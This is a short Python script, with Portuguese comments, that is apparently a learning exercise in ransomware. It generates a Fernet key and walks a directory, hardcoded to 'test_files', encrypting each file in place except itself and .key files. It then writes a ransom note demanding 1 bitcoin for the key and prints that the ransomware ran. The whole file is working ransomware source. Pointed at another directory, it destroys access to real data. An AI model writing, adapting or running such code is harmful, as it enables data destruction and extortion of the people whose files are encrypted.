from cryptography.fernet import Fernet 
import os 

#1. gerar uma chave de criptografia e salvar.

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

#2. carregar a chave salva 
def carregar_chave():
    return open("chave.key", "rb").read()

#3. criptografar um unico arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

#4. encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransowere.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

#5. mensagem de resgate 
def criar_mensagem_restage():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("seus arquivos foram criptografados!\n")
        f.write("envia 1 bitcoin para o endreço x e envie o comprovante\n")
        f.write("depois disso, enviaremos a chave para recuperar seus dados\n")

#6. execuçao principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_restage()
    print("ransowere executado! arquivos criptografados")

if __name__=="__main__":
    main()